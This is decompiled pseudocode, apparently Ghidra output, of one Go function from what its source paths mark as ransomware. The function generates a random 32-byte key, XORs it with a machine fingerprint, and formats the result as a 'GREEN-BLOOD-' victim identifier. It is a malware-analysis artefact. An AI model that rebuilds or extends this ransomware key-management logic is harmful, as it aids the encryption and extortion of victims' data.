
/* WARNING: Unknown calling convention */
/* Name: main.NewKeyManager
   Start: 004d95c0
   End: 004d97e0 */

void main_NewKeyManager(void)

{
  int extraout_RAX;
  uintptr *extraout_RAX_00;
  int *extraout_RAX_01;
  int *extraout_RAX_02;
  int *piVar1;
  int extraout_RAX_03;
  int extraout_RAX_04;
  int extraout_RAX_05;
  int extraout_RCX;
  int iVar2;
  int extraout_RBX;
  uint extraout_RBX_00;
  int extraout_RBX_01;
  uintptr *puVar3;
  int *extraout_R11;
  int *extraout_R11_00;
  int unaff_R14;
  undefined8 in_stack_ffffffffffffff98;
  undefined8 in_stack_ffffffffffffffa0;
  runtime__type *local_18 [2];
  
                    /* /root/victims/ransom/daf/enc.go:146 */
  while (&stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
                    /* /root/victims/ransom/daf/enc.go:146 */
    runtime_morestack_noctxt();
  }
                    /* /root/victims/ransom/daf/enc.go:147 */
  runtime_makeslice(&datatype_Uint8_uint8,0x20,0x20);
                    /* /root/victims/ransom/daf/enc.go:148 */
  crypto_rand_Read(extraout_RAX,0x20,0x20);
  if (extraout_RBX != 0) {
                    /* /root/victims/ransom/daf/enc.go:149 */
    local_18[0] = *(runtime__type **)(extraout_RBX + 8);
    fmt_Errorf("failed to generate key: %v",0x1a,local_18,1,1);
    return;
  }
  main_getMachineFingerprint();
                    /* /root/victims/ransom/daf/enc.go:153 */
  if (extraout_RCX != 0) {
                    /* /root/victims/ransom/daf/enc.go:154 */
    return;
  }
                    /* /root/victims/ransom/daf/enc.go:152 */
                    /* /root/victims/ransom/daf/enc.go:157 */
  runtime_newobject(&datatype_Struct_main_KeyManager);
                    /* /root/victims/ransom/daf/enc.go:158 */
  extraout_RAX_01[1] = 0x20;
  extraout_RAX_01[2] = 0x20;
  piVar1 = extraout_RAX_01;
  if (runtime_writeBarrier._0_4_ != 0) {
    runtime_gcWriteBarrier2();
    *extraout_R11 = extraout_RAX;
                    /* /root/victims/ransom/daf/enc.go:159 */
    extraout_R11[1] = (int)extraout_RAX_00;
    piVar1 = extraout_RAX_02;
  }
                    /* /root/victims/ransom/daf/enc.go:157 */
                    /* /root/victims/ransom/daf/enc.go:158 */
  *piVar1 = extraout_RAX;
                    /* /root/victims/ransom/daf/enc.go:159 */
  piVar1[6] = extraout_RBX_00;
  piVar1[5] = (int)extraout_RAX_00;
                    /* /root/victims/ransom/daf/enc.go:163 */
  puVar3 = extraout_RAX_00;
  if (extraout_RAX_00 == (uintptr *)0x0) {
    puVar3 = &runtime_zerobase;
  }
                    /* /root/victims/ransom/daf/enc.go:164 */
  runtime_makeslice(&datatype_Uint8_uint8,0x20,0x20);
                    /* /root/victims/ransom/daf/enc.go:165 */
  iVar2 = 0;
  while( true ) {
                    /* /root/victims/ransom/daf/enc.go:165 */
    if (0x1f < iVar2) {
                    /* /root/victims/ransom/daf/enc.go:168 */
      runtime_convTslice(extraout_RAX_03,0x20,0x20);
      local_18[0] = &datatype_Slice___uint8;
      fmt_Sprintf("GREEN-BLOOD-%X",0xe,local_18,1,1);
      piVar1[4] = extraout_RBX_01;
      iVar2 = extraout_RAX_04;
      if (runtime_writeBarrier._0_4_ != 0) {
        runtime_gcWriteBarrier2();
        *extraout_R11_00 = extraout_RAX_05;
        extraout_R11_00[1] = piVar1[3];
        iVar2 = extraout_RAX_05;
      }
      piVar1[3] = iVar2;
                    /* /root/victims/ransom/daf/enc.go:170 */
      return;
    }
                    /* /root/victims/ransom/daf/enc.go:166 */
    if (extraout_RBX_00 == 0) break;
                    /* /root/victims/ransom/daf/enc.go:164 */
                    /* /root/victims/ransom/daf/enc.go:166 */
                    /* /root/victims/ransom/daf/enc.go:163 */
                    /* /root/victims/ransom/daf/enc.go:166 */
    if (extraout_RBX_00 <= (uint)(iVar2 % (int)extraout_RBX_00)) {
                    /* /root/victims/ransom/daf/enc.go:166 */
                    /* WARNING: Subroutine does not return */
      runtime_panicIndex(in_stack_ffffffffffffff98,in_stack_ffffffffffffffa0);
    }
                    /* /root/victims/ransom/daf/enc.go:166 */
    *(byte *)(extraout_RAX_03 + iVar2) =
         *(byte *)(iVar2 + extraout_RAX) ^ *(byte *)(iVar2 % (int)extraout_RBX_00 + (int)puVar3);
                    /* /root/victims/ransom/daf/enc.go:165 */
    iVar2 = iVar2 + 1;
                    /* /root/victims/ransom/daf/enc.go:166 */
  }
                    /* WARNING: Subroutine does not return */
  runtime_panicdivide();
}

